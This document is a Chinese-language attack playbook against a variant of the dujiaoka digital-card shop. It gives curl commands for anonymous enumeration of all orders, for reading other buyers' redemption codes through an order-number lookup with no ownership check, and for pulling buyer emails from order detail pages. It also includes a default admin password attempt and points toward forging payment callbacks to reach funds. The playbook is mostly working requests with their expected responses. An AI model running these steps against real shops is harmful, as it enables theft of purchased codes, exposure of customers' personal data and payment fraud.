# 独角数卡(dujiaoka)变体匿名订单枚举 + 按单号查单缺归属校验 + 直读已完成订单兑换凭证

## 指纹（先确认栈，别和 acg-faka 混）
- 独角数卡 dujiaoka 变体：Laravel，部署前缀 `/dujiaoka`，路由 `/user/api/index/<action>`（`query`/`secret`/`commodity`/`card`）。
- 与 **acg-faka 异次元发卡** 的区别：acg-faka 的 secret 参数名是 `tradeNo`、trade_no 为 18 位纯数字、query 强制图形验证码；**dujiaoka 变体** 的 secret 参数名是 `orderId`、trade_no 为 **16 位大写字母数字**（如 `REV7YFREJLHK52UG`、`GWK9DJEXHULKFLKS`）、query **无验证码**。
- 常见混部：前台 acg-faka 皮肤 + 后端 dujiaoka 路由同端口提供（本靶即如此）。
- 判框架：响应头含 `*_session` / `XSRF-TOKEN`；若 500 页出现 `Illuminate\` / `Whoops` 说明 APP_DEBUG 未关。

## 前置条件
- 目标可达（可能需经代理，如 `-x 127.0.0.1:7891`）。
- **无需任何 cookie/token/验证码/签名**（纯匿名）。

## 步骤 1：query 匿名批量枚举全站订单
```
curl -s -x <proxy> -A "$ARTEX_UA" \
 -X POST 'http://<TARGET>/user/api/index/query' \
 -H 'Content-Type: application/json' \
 --data '{"keywords":"1"}'
```
- `keywords` 走 **LIKE '%kw%'**：传 `"1"` / `"a"` 等单字符即批量命中；JSON body 与 form body（`keywords=%25`）均可，以实际回显为准。
- 判据：`200 {"code":200,"data":[{id,trade_no,title,status,amount,created_at},...]}`，data 非空即成立；遍历 0-9/a-z 单字符可累计数百条唯一订单（本靶 284 条）。
- `keywords` 为空 → `{"code":500,"msg":"请输入订单号或邮箱"}`（可作 oracle）。

## 步骤 2：secret 按单号查任意订单（缺买家归属校验）
```
curl -s -x <proxy> -A "$ARTEX_UA" \
 -X POST 'http://<TARGET>/user/api/index/secret' \
 -H 'Content-Type: application/json' \
 --data '{"orderId":"<步骤1 拿到的 trade_no>","password":""}'
```
- 参数名是 **`orderId`**（不是 `tradeNo`）；`orderId=<纯数字>` 回「订单不存在」→ 查的是 order_sn 不是自增 id。
- **关键判据**：完成态（本例 `status=4`）订单 → `200 {"code":200,"data":["<兑换凭证>",...]}`，凭单号无鉴权直读他人已交付的兑换凭证（本靶实测 `{"orderId":"GWK9DJEXHULKFLKS"}` → `["TEST-19-4a39f6c0"]`）。未完成订单 → 「订单未完成」；不存在 → 「订单不存在」——两种报错构成状态 oracle。
- 门禁是 **「已完成」语义常量**（本例完成态 status=4，待支付 status=1/2），不是笼统的 status=1；判定时以「是否返回 data 数组非空」为唯一标准。

## 步骤 3：/detail-order-sn/{sn} 与 /bill/{sn} 匿名读订单详情（PII）
```
curl -s -x <proxy> -A "$ARTEX_UA" 'http://<TARGET>/detail-order-sn/<trade_no>'
curl -s -x <proxy> -A "$ARTEX_UA" 'http://<TARGET>/bill/<trade_no>'
```
- 判据：`200`，页面回显「订单号 / 邮箱 / 金额 / 状态 / 支付方式」。本靶实测 `1BTT9PKHZ6DI93LD` → 真实买家邮箱 `test@example.com`。
- 价值：泄露真实第三方买家 PII，可社工/凭据复用/配合 query 做买家画像。

## 失败/常见原因
- query data 为空：keywords 用了 `%` 未按格式编码，或目标版本已加验证码。
- secret 回「订单号不能为空」：参数名错，改 `orderId`。
- secret 回「订单未完成」：命中但订单非完成态——属**通道敞开未取到凭证**，别判成功；换 status=4 已完成单再试。
- 直连超时：加 `-x` 代理；回答判定题别让 python urllib 悄悄吃 `HTTP_PROXY`。

## 与资金链路的关（务实口径）
- 本接口能拿到订单号/金额/状态/PII，以及**已完成订单的兑换凭证内容**；但**不能下发资金**。走到资金面须另拿后台会话或支付通道密钥（见独角数卡后台弱凭据验证 + /admin/pay 易支付密钥条目），再伪造回调/代付。
- 本靶兑换凭证内容全为自造 `TEST-N-<hex>` 标记串（非真实品牌码），Apple Gift Card 订单皆 status=2 未交付、secret 返回空数组 → 对「资金实际下发」目标零产出。本条**不含到账证据**，资金链路未打通。
- 后台弱口令试探：`POST /admin/auth/login admin/admin888` → `422 {"errors":{"username":"账号或密码错误"}}`，默认口令未命中。
